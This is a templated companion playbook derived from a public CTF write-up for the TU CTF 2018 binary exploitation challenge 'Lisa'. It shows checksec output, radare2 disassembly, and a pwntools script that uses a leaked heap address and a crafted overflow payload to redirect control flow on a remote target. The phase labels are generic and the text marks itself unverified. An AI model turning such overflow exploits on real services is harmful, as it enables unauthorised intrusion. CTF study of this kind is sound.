# Lisa

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B79DCD3BB7356B53`
> Repository: ByteBandits/writeups
> Original path: tu-ctf-2018/pwn/lisa/jaiverma/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2018/pwn/lisa/jaiverma/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Tu CTF 2018
**Difficulty:** 

## Description

Public tu ctf 2018 write-up for Lisa.

## Concept

Reproduce the documented solution for Lisa and recover the flag.

## Objective

Reproduce the documented solution for Lisa and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/4 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, checksec, file, radare2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
vagrant@amy:~/share/lisa$ file lisa
lisa: ELF 32-bit LSB shared object, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=7f2cd300a5518deec5cb00e27dae466022fdacd9, not stripped
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
gdb-peda$ checksec
CANARY    : disabled
FORTIFY   : disabled
NX        : ENABLED
PIE       : ENABLED
RELRO     : Partial
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
...
│           0x00000d01      8d8340000000   lea eax, [ebx + 0x40]       ; "4" ; '@'
│           0x00000d07      8b10           mov edx, dword [eax]
│           0x00000d09      8d8348000000   lea eax, [ebx + 0x48]       ; 'H'
│           0x00000d0f      8b00           mov eax, dword [eax]
│           0x00000d11      6a2b           push 0x2b                   ; '+' ; size_t nbyte
│           0x00000d13      52             push edx                    ; void *buf
│           0x00000d14      50             push eax                    ; int fildes
│           0x00000d15      e836f8ffff     call sym.imp.read           ; ssize_t read(int fildes, void *buf, size_t nbyte)
│           0x00000d1a      83c40c         add esp, 0xc
│           0x00000d1d      e89cfaffff     call sym.checkPass
│           0x00000d22      b800000000     mov eax, 0
│           0x00000d27      8b5dfc         mov ebx, dword [local_4h]
│           0x00000d2a      c9             leave
└           0x00000d2b      c3             ret
...

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** [0x000005f0]> pdf @sym.checkPass
┌ (fcn) sym.checkPass 68
│   sym.checkPass ();
│           ; var int local_18h @ ebp-0x18
│           ; CALL XREF from sym.main (0xd1d)
│           0x000007be      55             push ebp
│           0x000007bf      89e5           mov ebp, esp
│           0x000007c1      83ec18         sub esp, 0x18
│           0x000007c4      e863050000     call sym.__x86.get_pc_thunk.ax
│           0x000007c9      0537380000     add eax, 0x3837             ; '78'
│           0x000007ce      8d9040000000   lea edx, [eax + 0x40]       ; "4" ; '@'
│           0x000007d4      8b12           mov edx, dword [edx]
│           0x000007d6      8d8044000000   lea eax, [eax + 0x44]       ; 'D'
│           0x000007dc      8b00           mov eax, dword [eax]
│           0x000007de      52             push edx
│           0x000007df      50             push eax
│           0x000007e0      e8aeffffff     call sym.doStrcmp
│           0x000007e5      83c408         add esp, 8
│           0x000007e8      85c0           test eax, eax
│       ┌─< 0x000007ea      7407           je 0x7f3
│       │   0x000007ec      e811000000     call sym.lisa
│      ┌──< 0x000007f1      eb0c

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
vagrant@amy:~/share/lisa$ ./lisa
Here's your share: 0x56bc7008
What? The Mona Lisa!
Look, if you want somethin' from me, I'm gonna need somethin' from you alright...
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```python
from pwn import *

context(arch='i386', os='linux')
# p = process('./lisa')
p = remote('{target_ip}', 12345)

p.recvuntil('share: ')
leak = p.recvuntil('\n').strip()
leak = int(leak, 16)
heap_base = leak & 0xfffffff0

payload = ''
payload += p32(0)
payload += p32(leak)
payload += p32(1)
p.sendline(payload)

payload = ''
payload += 'a' * 24
payload += 'cccc'
payload += '\x15'
payload = payload.ljust(0x2b, '\x00')

p.send(payload)
p.send('\x00')

s = p.recv()
print s
p.interactive()
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `tu-ctf-2018/pwn/lisa/jaiverma/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2018/pwn/lisa/jaiverma/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
